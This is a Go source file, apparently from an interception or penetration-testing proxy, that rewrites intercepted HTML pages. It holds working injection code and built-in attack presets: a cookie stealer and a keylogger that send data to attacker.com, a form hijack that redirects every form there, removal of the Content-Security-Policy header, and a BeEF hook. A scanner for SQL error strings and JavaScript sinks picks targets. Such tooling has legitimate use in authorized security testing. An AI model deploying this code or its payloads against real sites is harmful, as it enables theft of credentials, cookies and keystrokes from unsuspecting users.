// Package dom implements HTML DOM manipulation and injection capabilities.
package dom

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"regexp"
	"strings"

	"golang.org/x/net/html"
	"golang.org/x/net/html/atom"
)

// RuleType identifies the type of DOM manipulation.
type RuleType string

const (
	RuleInjectScript   RuleType = "inject_script"
	RuleModifyForm     RuleType = "modify_form"
	RuleReplaceElement RuleType = "replace_element"
	RuleInjectCSS      RuleType = "inject_css"
	RuleStripHeader    RuleType = "strip_header"
)

// Action identifies the DOM action to perform.
type Action string

const (
	ActionInject        Action = "inject"
	ActionReplaceAction Action = "replace_action"
	ActionReplace       Action = "replace"
	ActionRemove        Action = "remove"
)

// Position identifies where to inject content.
type Position string

const (
	PositionHead   Position = "head"
	PositionStart  Position = "start"
	PositionBody   Position = "body"
	PositionAppend Position = "append"
)

// Rule represents a DOM manipulation rule.
type Rule struct {
	ID               int      `json:"id"`
	Name             string   `json:"name"`
	Description      string   `json:"description,omitempty"`
	RuleType         RuleType `json:"rule_type"`
	TargetURLPattern string   `json:"target_url_pattern,omitempty"`
	CSSSelector      string   `json:"css_selector,omitempty"`
	Action           Action   `json:"action"`
	Payload          string   `json:"payload"`
	Position         Position `json:"position"`
	Enabled          bool     `json:"enabled"`
}

// Modification records what was changed in the HTML.
type Modification struct {
	RuleName string `json:"rule"`
	RuleType string `json:"type"`
}

// ApplyResult holds the result of applying rules.
type ApplyResult struct {
	HTML          string         `json:"html"`
	Modifications []Modification `json:"modifications"`
}

// Preset represents a predefined DOM rule template.
type Preset struct {
	Name        string   `json:"name"`
	RuleType    RuleType `json:"rule_type"`
	Action      Action   `json:"action"`
	Payload     string   `json:"payload"`
	Position    Position `json:"position,omitempty"`
	Description string   `json:"description"`
}

// GetPresets returns all available preset rules.
func GetPresets() []Preset {
	return []Preset{
		{
			Name:        "XSS Test Injection",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "alert(1)",
			Position:    PositionBody,
			Description: "Injects simple alert(1)",
		},
		{
			Name:        "Form Hijack",
			RuleType:    RuleModifyForm,
			Action:      ActionReplaceAction,
			Payload:     "http://attacker.com/log",
			Description: "Redirects all forms to attacker",
		},
		{
			Name:        "Cookie Stealer",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "new Image().src='http://attacker.com/?c='+document.cookie",
			Position:    PositionBody,
			Description: "Exfiltrates cookies via image",
		},
		{
			Name:        "CSP Bypass",
			RuleType:    RuleStripHeader,
			Action:      ActionRemove,
			Payload:     "Content-Security-Policy",
			Description: "Removes CSP header",
		},
		{
			Name:        "Keylogger",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "document.onkeypress = function(e) { new Image().src='http://attacker.com/k?k='+e.key; }",
			Position:    PositionBody,
			Description: "Simple keylogger",
		},
		{
			Name:        "BeEF Hook",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "http://beef:3000/hook.js",
			Position:    PositionHead,
			Description: "Injects BeEF hook",
		},
	}
}

// ExecuteRule applies a single DOM rule to HTML content.
// Deprecated: Uses regex-based manipulation. Prefer ExecuteRuleParsed for
// InjectScript, ModifyForm, and ReplaceElement which use golang.org/x/net/html.
func ExecuteRule(htmlContent string, rule Rule) (string, bool) {
	modifiedHTML := htmlContent
	modified := false

	switch rule.RuleType {
	case RuleInjectScript:
		scriptTag := scriptMarkup(rule.Payload)

		switch rule.Position {
		case PositionHead:
			modifiedHTML = strings.Replace(htmlContent, "</head>", scriptTag+"</head>", 1)
		case PositionStart:
			bodyRe := regexp.MustCompile(`(?i)<body([^>]*)>`)
			modifiedHTML = bodyRe.ReplaceAllString(htmlContent, "<body$1>"+scriptTag)
		default: // body/append
			modifiedHTML = strings.Replace(htmlContent, "</body>", scriptTag+"</body>", 1)
		}
		modified = htmlContent != modifiedHTML

	case RuleModifyForm:
		if rule.Action == ActionReplaceAction {
			formRe := regexp.MustCompile(`(?i)<form([^>]*)action=["']([^"']*)["']([^>]*)>`)
			modifiedHTML = formRe.ReplaceAllStringFunc(htmlContent, func(match string) string {
				// Replace the action attribute
				actionRe := regexp.MustCompile(`(?i)action=["'][^"']*["']`)
				return actionRe.ReplaceAllString(match, fmt.Sprintf(`action="%s"`, rule.Payload))
			})
			modified = htmlContent != modifiedHTML
		}

	case RuleReplaceElement:
		sel := rule.CSSSelector
		var re *regexp.Regexp
		if strings.HasPrefix(sel, "#") {
			id := sel[1:]
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<[a-z]+[^>]+id=["']%s["'][^>]*>.*?</[a-z]+>`, regexp.QuoteMeta(id)))
		} else if strings.HasPrefix(sel, ".") {
			cls := sel[1:]
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<[a-z]+[^>]+class=["'][^"']*\b%s\b[^"']*["'][^>]*>.*?</[a-z]+>`, regexp.QuoteMeta(cls)))
		} else {
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<%s(\s[^>]*)?>.*?</%s>`, regexp.QuoteMeta(sel), regexp.QuoteMeta(sel)))
		}
		modifiedHTML = re.ReplaceAllString(htmlContent, rule.Payload)
		modified = htmlContent != modifiedHTML

	case RuleInjectCSS:
		styleTag := fmt.Sprintf("<style>%s</style>", rule.Payload)
		modifiedHTML = strings.Replace(htmlContent, "</head>", styleTag+"</head>", 1)
		modified = htmlContent != modifiedHTML

	case RuleStripHeader:
		headerRe := regexp.MustCompile(fmt.Sprintf(`(?im)^%s:.*\r?\n`, regexp.QuoteMeta(rule.Payload)))
		modifiedHTML = headerRe.ReplaceAllString(htmlContent, "")
		modified = htmlContent != modifiedHTML
	}

	return modifiedHTML, modified
}

// ApplyRules applies all enabled rules to HTML content, optionally filtering by URL.
func ApplyRules(htmlContent string, url string, rules []Rule) ApplyResult {
	currentHTML := htmlContent
	var modifications []Modification

	for _, rule := range rules {
		if !rule.Enabled {
			continue
		}

		// Check URL pattern match
		if rule.TargetURLPattern != "" && url != "" {
			if !strings.Contains(url, rule.TargetURLPattern) {
				re, err := regexp.Compile(rule.TargetURLPattern)
				if err != nil || !re.MatchString(url) {
					continue
				}
			}
		}

		newHTML, modified := ExecuteRuleParsed(currentHTML, rule)
		if modified {
			currentHTML = newHTML
			modifications = append(modifications, Modification{
				RuleName: rule.Name,
				RuleType: string(rule.RuleType),
			})
		}
	}

	return ApplyResult{
		HTML:          currentHTML,
		Modifications: modifications,
	}
}

// DetectInjectionPoints finds potential injection points in a response body.
func DetectInjectionPoints(responseBody, targetURL string) []InjectionPoint {
	var points []InjectionPoint

	// Check URL parameters for reflection
	if targetURL != "" && strings.Contains(targetURL, "?") {
		idx := strings.Index(targetURL, "?")
		queryStr := targetURL[idx+1:]
		pairs := strings.Split(queryStr, "&")
		for _, pair := range pairs {
			parts := strings.SplitN(pair, "=", 2)
			if len(parts) == 2 {
				points = append(points, InjectionPoint{
					Type:       "reflected_param",
					Location:   "url",
					Parameter:  parts[0],
					Evidence:   parts[1],
					Confidence: "medium",
				})
			}
		}
	}

	if responseBody != "" {
		// HTML forms
		if strings.Contains(responseBody, "<form") {
			points = append(points, InjectionPoint{Type: "html_form", Location: "body", Confidence: "high"})
		}
		if strings.Contains(responseBody, "<input") {
			points = append(points, InjectionPoint{Type: "input_field", Location: "body", Confidence: "medium"})
		}
		if strings.Contains(responseBody, `type="hidden"`) {
			points = append(points, InjectionPoint{Type: "hidden_field", Location: "body", Confidence: "low"})
		}

		// Error patterns
		errorPatterns := []struct {
			Pattern string
			Type    string
		}{
			{"SQL syntax", "sql_error_mysql"},
			{"ORA-", "sql_error_oracle"},
			{"PostgreSQL query", "sql_error_postgres"},
			{"Microsoft OLE DB", "sql_error_mssql"},
			{"syntax error", "generic_error"},
		}
		for _, ep := range errorPatterns {
			if strings.Contains(responseBody, ep.Pattern) {
				points = append(points, InjectionPoint{
					Type:       ep.Type,
					Location:   "response",
					Evidence:   ep.Pattern,
					Confidence: "high",
				})
			}
		}

		// JavaScript sinks
		sinks := []string{"eval(", "innerHTML", "document.write", "setTimeout(", "setInterval("}
		for _, sink := range sinks {
			if strings.Contains(responseBody, sink) {
				points = append(points, InjectionPoint{
					Type:       "js_sink",
					Location:   "response",
					Parameter:  sink,
					Confidence: "medium",
				})
			}
		}
	}

	return points
}

type InjectionPoint struct {
	Type       string `json:"type"`
	Location   string `json:"location"`
	Parameter  string `json:"parameter,omitempty"`
	Evidence   string `json:"evidence,omitempty"`
	Confidence string `json:"confidence"`
}

func SaveRules(path string, rules []Rule) error {
	data, err := json.MarshalIndent(rules, "", "  ")
	if err != nil {
		return err
	}
	return os.WriteFile(path, data, 0644)
}

func LoadRules(path string) ([]Rule, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsNotExist(err) {
			return nil, nil
		}
		return nil, err
	}
	var rules []Rule
	if err := json.Unmarshal(data, &rules); err != nil {
		return nil, err
	}
	return rules, nil
}

// ---------------------------------------------------------------------------
// HTML-parser-based implementations (golang.org/x/net/html).
// These replace the fragile regex patterns in ExecuteRule for key operations.
// ---------------------------------------------------------------------------

// renderNode serialises an html.Node tree back to a string.
func renderNode(n *html.Node) string {
	var buf bytes.Buffer
	_ = html.Render(&buf, n)
	return buf.String()
}

// findFirst walks the tree depth-first and returns the first node matching fn.
func findFirst(n *html.Node, fn func(*html.Node) bool) *html.Node {
	if fn(n) {
		return n
	}
	for c := n.FirstChild; c != nil; c = c.NextSibling {
		if found := findFirst(c, fn); found != nil {
			return found
		}
	}
	return nil
}

// scriptMarkup turns an inject_script payload into markup: a URL becomes
// <script src>, markup (anything starting with "<", such as <script>,
// <img onerror> or a comment) is used as is, and anything else is treated as
// JavaScript and wrapped in <script>.
func scriptMarkup(payload string) string {
	p := strings.TrimSpace(payload)
	switch {
	case strings.HasPrefix(p, "<"):
		return payload
	case strings.HasPrefix(p, "http://") || strings.HasPrefix(p, "https://"):
		return fmt.Sprintf(`<script src="%s"></script>`, html.EscapeString(p))
	default:
		return fmt.Sprintf("<script>%s</script>", payload)
	}
}

// InjectScriptParsed injects a <script> tag into parsed HTML at the given
// position (head, start, body/append). Returns the modified HTML and whether
// the injection succeeded.
func InjectScriptParsed(htmlContent string, payload string, position Position) (string, bool) {
	scriptTag := scriptMarkup(payload)

	doc, err := html.Parse(strings.NewReader(htmlContent))
	if err != nil {
		return htmlContent, false
	}

	// Parse the script tag fragment so we insert real nodes.
	scriptNodes, err := html.ParseFragment(strings.NewReader(scriptTag), &html.Node{
		Type:     html.ElementNode,
		Data:     "body",
		DataAtom: atom.Body,
	})
	if err != nil || len(scriptNodes) == 0 {
		return htmlContent, false
	}

	inserted := false
	switch position {
	case PositionHead:
		head := findFirst(doc, func(n *html.Node) bool {
			return n.Type == html.ElementNode && n.DataAtom == atom.Head
		})
		if head != nil {
			for _, sn := range scriptNodes {
				head.AppendChild(sn)
			}
			inserted = true
		}
	case PositionStart:
		body := findFirst(doc, func(n *html.Node) bool {
			return n.Type == html.ElementNode && n.DataAtom == atom.Body
		})
		if body != nil {
			ref := body.FirstChild
			for _, sn := range scriptNodes {
				body.InsertBefore(sn, ref)
			}
			inserted = true
		}
	default: // body / append
		body := findFirst(doc, func(n *html.Node) bool {
			return n.Type == html.ElementNode && n.DataAtom == atom.Body
		})
		if body != nil {
			for _, sn := range scriptNodes {
				body.AppendChild(sn)
			}
			inserted = true
		}
	}

	if !inserted {
		return htmlContent, false
	}
	return renderNode(doc), true
}

// nodeMatchesSelector returns true if n matches a simple CSS selector (#id, .class, or tag).
func nodeMatchesSelector(n *html.Node, sel string) bool {
	if n.Type != html.ElementNode {
		return false
	}
	if strings.HasPrefix(sel, "#") {
		target := sel[1:]
		for _, a := range n.Attr {
			if a.Key == "id" && a.Val == target {
				return true
			}
		}
		return false
	}
	if strings.HasPrefix(sel, ".") {
		target := sel[1:]
		for _, a := range n.Attr {
			if a.Key == "class" {
				for _, cls := range strings.Fields(a.Val) {
					if cls == target {
						return true
					}
				}
			}
		}
		return false
	}
	return n.Data == sel
}

// cloneNode does a deep copy of an html.Node tree.
func cloneNode(n *html.Node) *html.Node {
	clone := &html.Node{
		Type:     n.Type,
		DataAtom: n.DataAtom,
		Data:     n.Data,
	}
	clone.Attr = make([]html.Attribute, len(n.Attr))
	copy(clone.Attr, n.Attr)
	for c := n.FirstChild; c != nil; c = c.NextSibling {
		child := cloneNode(c)
		clone.AppendChild(child)
	}
	return clone
}

// ReplaceElementParsed replaces elements matching a simple CSS selector with
// the given payload HTML. Supports #id, .class, and tag selectors.
func ReplaceElementParsed(htmlContent string, selector string, payload string) (string, bool) {
	doc, err := html.Parse(strings.NewReader(htmlContent))
	if err != nil {
		return htmlContent, false
	}

	replacementNodes, err := html.ParseFragment(strings.NewReader(payload), &html.Node{
		Type:     html.ElementNode,
		Data:     "body",
		DataAtom: atom.Body,
	})
	if err != nil {
		return htmlContent, false
	}

	replaced := false
	var walk func(n *html.Node)
	walk = func(n *html.Node) {
		for c := n.FirstChild; c != nil; {
			next := c.NextSibling
			if nodeMatchesSelector(c, selector) {
				for _, rn := range replacementNodes {
					n.InsertBefore(cloneNode(rn), c)
				}
				n.RemoveChild(c)
				replaced = true
			} else {
				walk(c)
			}
			c = next
		}
	}
	walk(doc)

	if !replaced {
		return htmlContent, false
	}
	return renderNode(doc), true
}

// ModifyFormActionParsed replaces the action attribute of all <form> elements
// using the HTML parser instead of regex.
func ModifyFormActionParsed(htmlContent string, newAction string) (string, bool) {
	doc, err := html.Parse(strings.NewReader(htmlContent))
	if err != nil {
		return htmlContent, false
	}

	modified := false
	var walk func(n *html.Node)
	walk = func(n *html.Node) {
		if n.Type == html.ElementNode && n.DataAtom == atom.Form {
			// A form without an action posts to the page itself; give it one
			// so every form is redirected.
			found := false
			for i, a := range n.Attr {
				if strings.EqualFold(a.Key, "action") {
					n.Attr[i].Val = newAction
					found = true
				}
			}
			if !found {
				n.Attr = append(n.Attr, html.Attribute{Key: "action", Val: newAction})
			}
			modified = true
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			walk(c)
		}
	}
	walk(doc)

	if !modified {
		return htmlContent, false
	}
	return renderNode(doc), true
}

// RemoveElementsParsed removes all elements matching a simple CSS selector
// (#id, .class, or tag name) from the HTML.
func RemoveElementsParsed(htmlContent string, selector string) (string, bool) {
	doc, err := html.Parse(strings.NewReader(htmlContent))
	if err != nil {
		return htmlContent, false
	}

	removed := false
	var walk func(n *html.Node)
	walk = func(n *html.Node) {
		for c := n.FirstChild; c != nil; {
			next := c.NextSibling
			if nodeMatchesSelector(c, selector) {
				n.RemoveChild(c)
				removed = true
			} else {
				walk(c)
			}
			c = next
		}
	}
	walk(doc)

	if !removed {
		return htmlContent, false
	}
	return renderNode(doc), true
}

// ExecuteRuleParsed applies a DOM rule using the HTML parser for InjectScript,
// ModifyForm, and ReplaceElement. Falls back to ExecuteRule for other types
// (InjectCSS, StripHeader) which are simple string operations.
func ExecuteRuleParsed(htmlContent string, rule Rule) (string, bool) {
	switch rule.RuleType {
	case RuleInjectScript:
		return InjectScriptParsed(htmlContent, rule.Payload, rule.Position)
	case RuleModifyForm:
		if rule.Action == ActionReplaceAction {
			return ModifyFormActionParsed(htmlContent, rule.Payload)
		}
		return htmlContent, false
	case RuleReplaceElement:
		if rule.Action == ActionRemove {
			return RemoveElementsParsed(htmlContent, rule.CSSSelector)
		}
		return ReplaceElementParsed(htmlContent, rule.CSSSelector, rule.Payload)
	default:
		// InjectCSS and StripHeader are simple string operations; regex is fine.
		return ExecuteRule(htmlContent, rule)
	}
}
